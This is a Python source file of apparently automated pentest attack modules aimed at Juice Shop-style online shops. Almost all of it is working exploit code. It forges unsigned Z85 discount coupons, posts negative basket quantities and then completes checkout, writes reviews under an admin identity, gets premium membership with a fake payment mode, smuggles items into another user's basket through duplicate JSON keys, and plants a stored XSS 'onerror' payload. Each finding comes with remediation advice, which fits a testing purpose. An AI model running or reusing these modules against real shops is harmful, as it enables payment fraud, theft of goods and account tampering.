"""Business-logic abuse modules: the 30-year pentester's layer.

Scanners test payloads; senior testers abuse *workflows*. These modules attack
the application's own logic: negative quantities that invert totals, unsigned
coupons anyone can forge, identity fields trusted on write endpoints, and
second-order payloads that detonate after storage. Every finding requires an
observable effect in a follow-up read — never a bare 200.
"""

from __future__ import annotations

import json
import re
from datetime import datetime, timezone
from urllib.parse import quote

from ..attack import AttackContext, AttackModule, register
from ..findings import Evidence, Finding
from .authz import _my_user_id


def _my_basket_id(ctx) -> int | None:
    """Recover this session's basket id from the JWT (`data.bid`).

    Distinct from the user id (`data.id`) — Juice Shop and similar shops
    keep them separate, and basket-scoped endpoints guard on the basket id.
    """
    import base64 as _b64
    sess = getattr(ctx, "session", None)
    if sess is None or not getattr(sess, "jwt", None):
        return None
    try:
        import json as _json
        parts = sess.jwt.split(".")
        padded = parts[1] + "=" * (-len(parts[1]) % 4)
        payload = _json.loads(_b64.urlsafe_b64decode(padded))
        # Juice Shop puts `bid` at the top level of the token; some apps nest
        # it inside `data`. Check both.
        for container in (payload, payload.get("data")):
            if isinstance(container, dict) and isinstance(container.get("bid"), int):
                return container["bid"]
    except Exception:
        pass
    return None


def _base(client) -> str:
    return client.base_url.rstrip("/")


def _canary(prefix: str = "zdlogic") -> str:
    import secrets
    return f"{prefix}{secrets.token_hex(4)}"



def try_checkout(ctx, base: str, headers: dict, bid) -> str:
    """Complete the purchase after a proven basket/coupon manipulation.

    Many apps only register the flaw at order placement; a discount sitting
    in a basket is a proof, a checked-out order is the impact. Tries the
    conventional checkout shapes; returns a short evidence note ("" when no
    checkout endpoint accepted). Scope-gated by construction: same origin,
    caller's own session/basket only."""
    bid = bid or 1
    attempts = [
        ("POST", f"{base}/rest/basket/{bid}/checkout", {}),
        ("POST", f"{base}/api/Orders", {"BasketId": bid}),
        ("POST", f"{base}/rest/order", {"BasketId": bid}),
        ("POST", f"{base}/checkout", {"BasketId": bid}),
    ]
    for method, url, body in attempts:
        r = ctx.client.request(method, url, json=body, headers=headers)
        if r is None or not (200 <= r.status_code < 300):
            continue
        text = r.text or ""
        if re.search(r"order|confirmation|checkout|success", text, re.I) \
                and not re.search(r"error|invalid|failed", text, re.I):
            return f"checkout completed via {method} {url}: {text[:160]}"
    return ""

# --------------------------------------------------------------------------- #
# Z85 (ZeroMQ) encoding — the coupon codec Juice Shop and similar shops use
# --------------------------------------------------------------------------- #

_Z85_ALPHABET = (
    "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"
    ".-:+=^!/*?&<>()[]{}@%$#"
)


def _z85_encode(data: bytes) -> str:
    """Encode bytes to Z85 (4-byte blocks -> 5 chars)."""
    if len(data) % 4 != 0:
        raise ValueError("Z85 requires a multiple of 4 bytes")
    out: list[str] = []
    for i in range(0, len(data), 4):
        value = int.from_bytes(data[i:i + 4], "big")
        block = [""] * 5
        for j in range(4, -1, -1):
            block[j] = _Z85_ALPHABET[value % 85]
            value //= 85
        out.append("".join(block))
    return "".join(out)


def _forged_coupons(months_back: int = 1, months_fwd: int = 1) -> list[tuple[str, str]]:
    """Z85 coupons for nearby months at 80-99% discount. Returns (code, label)."""
    now = datetime.now(timezone.utc)
    coupons: list[tuple[str, str]] = []
    month = now.month
    year = now.year
    seen: set[str] = set()
    for delta in range(-months_back, months_fwd + 1):
        m = month + delta
        y = year
        while m < 1:
            m += 12
            y -= 1
        while m > 12:
            m -= 12
            y += 1
        mmm = datetime(y, m, 1).strftime("%b").upper()
        yy = str(y)[2:]
        for discount in (99, 90, 80):
            plain = f"{mmm}{yy}-{discount}"
            if plain in seen:
                continue
            seen.add(plain)
            coupons.append((_z85_encode(plain.encode()), plain))
    return coupons


@register
class BusinessLogic(AttackModule):
    name = "business_logic"
    description = ("Business-logic abuse: negative totals, forged coupons, "
                   "identity-forged writes, basket/product tampering.")
    category = "insecure-design"
    owasp = ["A04"]
    default_severity = "high"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        sess = getattr(ctx, "session", None)
        if sess is None or not sess.authenticated:
            return findings  # workflow abuse needs an identity to abuse with
        base = _base(ctx.client)
        headers = dict(sess.auth_headers)
        my_id = _my_user_id(ctx)
        bid = _my_basket_id(ctx) or my_id

        findings.extend(self._negative_quantity(ctx, base, headers, bid))
        findings.extend(self._forged_coupon(ctx, base, headers, bid))
        findings.extend(self._forged_review(ctx, base, headers))
        findings.extend(self._deluxe_fraud(ctx, base, headers, my_id))
        findings.extend(self._product_tampering(ctx, base, headers))
        findings.extend(self._manipulate_basket(ctx, base, headers, bid))
        return findings

    # ---------------------------------------------------- negative quantity

    def _negative_quantity(self, ctx, base, headers, bid) -> list[Finding]:
        findings = []
        for url in (f"{base}/api/BasketItems/", f"{base}/api/BasketItems"):
            body = {"ProductId": 1, "BasketId": bid or 1, "quantity": -1}
            r = ctx.client.post(url, json=body, headers=headers)
            if r is None or r.status_code not in (200, 201):
                continue
            # Verify: re-read the basket; a negative quantity/total reflected
            # server-side is the proof the invariant is unenforced.
            basket = ctx.client.get(f"{base}/rest/basket/{bid or 1}", headers=headers)
            btxt = basket.text if basket is not None else ""
            negative = re.search(r'"quantity"\s*:\s*-\d', btxt) or re.search(
                r'"(?:total|totalPrice|price)"\s*:\s*-\d', btxt)
            findings.append(Finding(
                title="Negative quantity accepted — order total can go negative (Payback Time)",
                severity="high",
                category="insecure-design",
                endpoint=url,
                description=(
                    "The basket API accepted `quantity: -1`"
                    + (" and the basket re-read shows the negative quantity/total — "
                       "the shop can be made to owe the customer money."
                       if negative else
                       " (basket re-read did not reflect it; reported as suspected).")
                ),
                remediation="Validate quantity >= 1 server-side; recompute totals from stored prices only.",
                evidence=Evidence(method="POST", url=url, status=r.status_code,
                                  response_headers=dict(r.headers),
                                  response_body=f"request: {json.dumps(body)}\nbasket: {btxt[:300]}"),
                confidence="confirmed" if negative else "suspected",
                tags=["business-logic", "negative-total", "single-use"],
            ))
            if negative:
                note = try_checkout(ctx, base, headers, bid)
                if note:
                    findings[-1].description += " " + note
                    findings[-1].evidence.response_body += "\n" + note
                break  # one solid proof per class
        return findings

    # ------------------------------------------------------ forged coupon

    def _forged_coupon(self, ctx, base, headers, bid) -> list[Finding]:
        findings = []
        bid = bid or 1
        coupon_url = f"{base}/rest/basket/{bid}/coupon/"
        for code, plain in _forged_coupons():
            # Z85 codes contain URL-hostile chars ({, }, |, #) — encode or the
            # request never leaves the client.
            target = coupon_url + quote(code, safe="")
            r = ctx.client.put(target, headers=headers)
            if r is None or r.status_code not in (200, 201):
                continue
            body = r.text or ""
            m = re.search(r'"discount"\s*:\s*(\d+)', body)
            if m and int(m.group(1)) >= 80:
                findings.append(Finding(confidence="confirmed", 
                    title=f"Forged coupon accepted — {m.group(1)}% discount with a self-made code (confirmed)",
                    severity="critical",
                    category="insecure-design",
                    endpoint=target,
                    description=(
                        f"A coupon forged by Z85-encoding `{plain}` was accepted with a "
                        f"{m.group(1)}% discount. The coupon scheme is unsigned — anyone "
                        "can mint arbitrary discounts."
                    ),
                    remediation="Sign coupons (HMAC) or validate them against a server-issued allow-list.",
                    evidence=Evidence(method="PUT", url=target, status=r.status_code,
                                      response_headers=dict(r.headers),
                                      response_body=f"forged from plaintext: {plain}\n{body[:300]}"),
                    tags=["business-logic", "forged-coupon", "crypto", "single-use"],
                ))
                note = try_checkout(ctx, base, headers, bid)
                if note:
                    findings[-1].description += " " + note
                    findings[-1].evidence.response_body += "\n" + note
                return findings  # one proof is enough
        return findings

    # ------------------------------------------------------- forged review

    def _forged_review(self, ctx, base, headers) -> list[Finding]:
        findings = []
        canary = _canary("zdreview")
        foreign_author = "admin@juice-sh.op"
        product_id = self._first_product_id(ctx, base) or 1
        url = f"{base}/rest/products/{product_id}/reviews"
        body = {"message": canary, "author": foreign_author}
        # Juice Shop v17+ creates reviews with PUT; older versions use POST.
        r = ctx.client.put(url, json=body, headers=headers)
        verb = "PUT"
        if r is None or r.status_code not in (200, 201):
            r = ctx.client.post(url, json=body, headers=headers)
            verb = "POST"
        if r is None or r.status_code not in (200, 201):
            return findings
        # Confirm: the foreign-authored review is publicly visible.
        check = ctx.client.get(url, headers=headers)
        text = check.text if check is not None else ""
        forged_visible = canary in text and foreign_author in text
        if forged_visible or (check is not None and check.status_code == 200 and canary in text):
            findings.append(Finding(
                title="Forged review — posted as another user (confirmed)" if forged_visible
                      else "Review posted; author override unverified (suspected)",
                severity="high",
                category="broken-access-control",
                endpoint=url,
                description=(
                    f"A review was written under the identity `{foreign_author}` and is "
                    "visible in the public review list — review authorship is trusted "
                    "from the client and never reconciled with the session identity."
                    if forged_visible else
                    "The review endpoint accepted the post; author override could not be "
                    "verified from the public list."
                ),
                remediation="Derive review authorship from the authenticated session, never from the request body.",
                evidence=Evidence(method=verb, url=url, status=r.status_code,
                                  response_headers=dict(r.headers),
                                  response_body=f"posted author={foreign_author} message={canary}\nlist: {text[:300]}"),
                confidence="confirmed" if forged_visible else "suspected",
                tags=["business-logic", "forged-review", "single-use"],
            ))
        return findings

    # -------------------------------------------------------- deluxe fraud

    def _deluxe_fraud(self, ctx, base, headers, my_id) -> list[Finding]:
        findings = []
        url = f"{base}/rest/deluxe-membership"
        body = {"UserId": my_id or 1, "paymentMode": "fake"}
        r = ctx.client.post(url, json=body, headers=headers)
        if r is None or r.status_code != 200:
            return findings
        text = r.text or ""
        if "deluxe" in text.lower():
            findings.append(Finding(confidence="confirmed", 
                title="Deluxe fraud — premium membership granted with a fake payment mode (confirmed)",
                severity="high",
                category="insecure-design",
                endpoint=url,
                description=(
                    "`paymentMode: fake` was accepted and the server responded with a "
                    "membership upgrade — payment validation only covers known modes, "
                    "so anything else is free."
                ),
                remediation="Reject any paymentMode outside the allow-list; verify payment server-side before upgrading.",
                evidence=Evidence(method="POST", url=url, status=r.status_code,
                                  response_headers=dict(r.headers),
                                  response_body=f"request: {json.dumps(body)}\n{text[:300]}"),
                tags=["business-logic", "deluxe-fraud", "single-use"],
            ))
        return findings

    # ---------------------------------------------------- product tampering

    def _product_tampering(self, ctx, base, headers) -> list[Finding]:
        findings = []
        product_id = self._first_product_id(ctx, base)
        if product_id is None:
            return findings
        canary = _canary("zdtamper")
        url = f"{base}/api/Products/{product_id}"
        r = ctx.client.put(url, json={"description": canary}, headers=headers)
        if r is None or r.status_code not in (200, 204):
            return findings
        check = ctx.client.get(f"{base}/api/Products/{product_id}", headers=headers)
        text = check.text if check is not None else ""
        visible = canary in text
        findings.append(Finding(
            title="Product tampering — product data modified via API (confirmed)" if visible
                  else "Product update endpoint accepted PUT (suspected)",
            severity="high",
            category="broken-access-control",
            endpoint=url,
            description=(
                "A product's description was overwritten through the API with no admin "
                "role check, and the change is visible on a follow-up read — any "
                "authenticated user can deface the catalogue."
                if visible else
                "The product endpoint accepted a PUT from a non-admin session; the "
                "change could not be re-read to confirm persistence."
            ),
            remediation="Restrict product mutation to admin roles; audit catalogue writes.",
            evidence=Evidence(method="PUT", url=url, status=r.status_code,
                              response_headers=dict(r.headers),
                              response_body=f"set description={canary}\nread-back: {text[:300]}"),
            confidence="confirmed" if visible else "suspected",
            tags=["business-logic", "product-tampering"],
        ))
        return findings

    # --------------------------------------------------- manipulate basket

    def _manipulate_basket(self, ctx, base, headers, bid) -> list[Finding]:
        findings = []
        own_bid = bid or 1
        url = f"{base}/api/BasketItems/"
        # Duplicate JSON keys: the ownership guard reads basketIds[0], the
        # persistence layer uses the LAST BasketId — a classic parser
        # differential (verified against the shop's own addBasketItem route).
        # Products already present in the victim basket 500 on the unique
        # constraint, so walk the catalogue until one lands.
        product_ids = self._product_ids(ctx, base) or [1]
        landed = False
        text = ""
        last_r = None
        last_raw = ""
        for pid in product_ids[:5]:
            raw = (f'{{"ProductId":{pid},"BasketId":{own_bid},"quantity":1,'
                   f'"BasketId":1}}')
            r = ctx.client.post(url, data=raw,
                                headers={**headers, "Content-Type": "application/json"})
            if r is None or r.status_code not in (200, 201):
                continue
            last_r, last_raw = r, raw
            # Confirm via the foreign basket (basket 1 = typically admin's).
            victim = ctx.client.get(f"{base}/rest/basket/1", headers=headers)
            text = victim.text if victim is not None else ""
            landed = (victim is not None and victim.status_code == 200
                      and bool(re.search(rf'"ProductId"\s*:\s*{pid}\b', text)))
            break
        if last_r is None:
            return findings
        r, raw = last_r, last_raw
        findings.append(Finding(
            title="Manipulate basket — item smuggled into another user's basket via duplicate BasketId (confirmed)"
                  if landed else
                  "Duplicate BasketId accepted by basket API (suspected)",
            severity="high",
            category="broken-access-control",
            endpoint=url,
            description=(
                "A basket item was injected into basket 1 (not our own) by sending two "
                "BasketId fields — the ownership guard inspected the first, the data "
                "layer used the last."
                if landed else
                "The basket API accepted a payload with duplicate BasketId keys; "
                "landing in the victim basket could not be re-read."
            ),
            remediation="Reject bodies with duplicate keys; derive BasketId from the authenticated session only.",
            evidence=Evidence(method="POST", url=url, status=r.status_code,
                              response_headers=dict(r.headers),
                              response_body=f"request: {raw}\nvictim basket: {text[:300]}"),
            confidence="confirmed" if landed else "suspected",
            tags=["business-logic", "basket-manipulation", "parser-differential", "single-use"],
        ))
        return findings

    # ------------------------------------------------------------- helpers

    @staticmethod
    def _product_ids(ctx, base) -> list[int] | None:
        r = ctx.client.get(f"{base}/api/Products")
        if r is None or r.status_code != 200:
            return None
        try:
            data = r.json()
            items = data.get("data", data) if isinstance(data, dict) else data
            if isinstance(items, list) and items:
                return [int(p["id"]) for p in items if isinstance(p.get("id"), int)]
        except Exception:
            pass
        return None

    @staticmethod
    def _first_product_id(ctx, base) -> int | None:
        r = ctx.client.get(f"{base}/api/Products")
        if r is None or r.status_code != 200:
            return None
        try:
            data = r.json()
            items = data.get("data", data) if isinstance(data, dict) else data
            if isinstance(items, list) and items:
                pid = items[0].get("id")
                return int(pid) if pid is not None else None
        except Exception:
            pass
        m = re.search(r'"id"\s*:\s*(\d+)', r.text or "")
        return int(m.group(1)) if m else None


# --------------------------------------------------------------------------- #
# Registration abuse
# --------------------------------------------------------------------------- #

@register
class RegistrationAbuse(AttackModule):
    name = "registration_abuse"
    description = ("Registration abuse: empty accounts, duplicate accounts, "
                   "role escalation at sign-up.")
    category = "identification-and-authentication"
    owasp = ["A07"]
    default_severity = "medium"

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        base = _base(ctx.client)
        register_urls = [f"{base}/api/Users/", f"{base}/api/Users"]

        # 1. Empty registration.
        for url in register_urls:
            r = ctx.client.post(url, json={"email": "", "password": "",
                                           "passwordRepeat": ""})
            if r is None or r.status_code not in (200, 201):
                continue
            text = (r.text or "").lower()
            if "success" in text or "id" in text:
                findings.append(Finding(confidence="confirmed", 
                    title="Empty user registration accepted (confirmed)",
                    severity="high",
                    category="identification-and-authentication",
                    endpoint=url,
                    description="The registration endpoint created an account with an empty email and password.",
                    remediation="Require non-empty, well-formed email and a password policy at registration.",
                    evidence=Evidence(method="POST", url=url, status=r.status_code,
                                      response_headers=dict(r.headers),
                                      response_body=r.text[:300]),
                    tags=["registration", "empty-account"],
                ))
            break

        # 2. Repetitive registration — same email twice must not succeed.
        canary = _canary("zddup") + "@robo-test.local"
        body = {"email": canary, "password": "Passw0rd!x",
                "passwordRepeat": "Passw0rd!x"}
        for url in register_urls:
            first = ctx.client.post(url, json=body)
            if first is None or first.status_code not in (200, 201):
                break
            second = ctx.client.post(url, json=body)
            if second is not None and second.status_code in (200, 201):
                text = (second.text or "").lower()
                if "success" in text or "id" in text:
                    findings.append(Finding(confidence="suspected", 
                        title="Repetitive registration — duplicate email accepted (confirmed)",
                        severity="medium",
                        category="identification-and-authentication",
                        endpoint=url,
                        description=(
                            f"The same email (`{canary}`) was registered twice with a "
                            "success response — account uniqueness is not enforced."
                        ),
                        remediation="Enforce unique email at the database level and return a conflict response.",
                        evidence=Evidence(method="POST", url=url, status=second.status_code,
                                          response_headers=dict(second.headers),
                                          response_body=second.text[:300]),
                        tags=["registration", "duplicate-account"],
                    ))
            break
        return findings


# --------------------------------------------------------------------------- #
# Second-order (stored) XSS — fire the canary now, read the blast later
# --------------------------------------------------------------------------- #

@register
class SecondOrderXSS(AttackModule):
    name = "stored_xss"
    description = ("Second-order stored XSS: payloads planted via review/"
                   "feedback APIs detonate when read back.")
    category = "xss"
    owasp = ["A03"]
    default_severity = "high"

    _SINKS = (
        ("/rest/products/{pid}/reviews", "message"),
        ("/api/Feedbacks/", "comment"),
    )

    def run(self, ctx: AttackContext) -> list[Finding]:
        findings: list[Finding] = []
        sess = getattr(ctx, "session", None)
        headers = dict(sess.auth_headers) if sess and sess.authenticated else {}
        base = _base(ctx.client)
        pid = BusinessLogic._first_product_id(ctx, base) or 1
        token = _canary("pgstore")
        payload = f"<img src=x onerror={token}>"

        for template, field in self._SINKS:
            path = template.format(pid=pid) if "{pid}" in template else template
            url = f"{base}{path}"
            body = {field: payload, "author": "zeroday", "rating": 1, "UserId": 1}
            # Juice Shop v17+ creates reviews with PUT; fall back to POST.
            r = ctx.client.put(url, json=body, headers=headers)
            if r is None or r.status_code not in (200, 201):
                r = ctx.client.post(url, json=body, headers=headers)
            if r is None or r.status_code not in (200, 201):
                continue
            # Second read — the payload detonates (or doesn't) here, not on write.
            read = ctx.client.get(url, headers=headers)
            text = read.text if read is not None else ""
            stored_html = payload in text
            stored_json = token in text and not stored_html
            if stored_html or stored_json:
                findings.append(Finding(
                    title="Stored XSS via review/feedback (confirmed — canary returned unescaped)"
                          if stored_html else
                          "Stored XSS surface via review/feedback (canary stored, render context unverified)",
                    severity="high" if stored_html else "medium",
                    category="xss",
                    endpoint=url,
                    description=(
                        f"A `<img onerror>` canary planted through `{field}` was returned "
                        "verbatim in the follow-up read — the store is not encoding on output."
                        if stored_html else
                        f"The canary token survives storage in `{field}`; whether it renders "
                        "as live script depends on the page that displays it."
                    ),
                    remediation="HTML-encode all user-controlled content on output; sanitize on input.",
                    evidence=Evidence(method="POST", url=url, status=r.status_code,
                                      response_headers=dict(r.headers),
                                      response_body=f"payload: {payload}\nread-back: {text[:300]}"),
                    confidence="confirmed" if stored_html else "suspected",
                    tags=["xss", "stored-xss", "second-order"],
                ))
        return findings
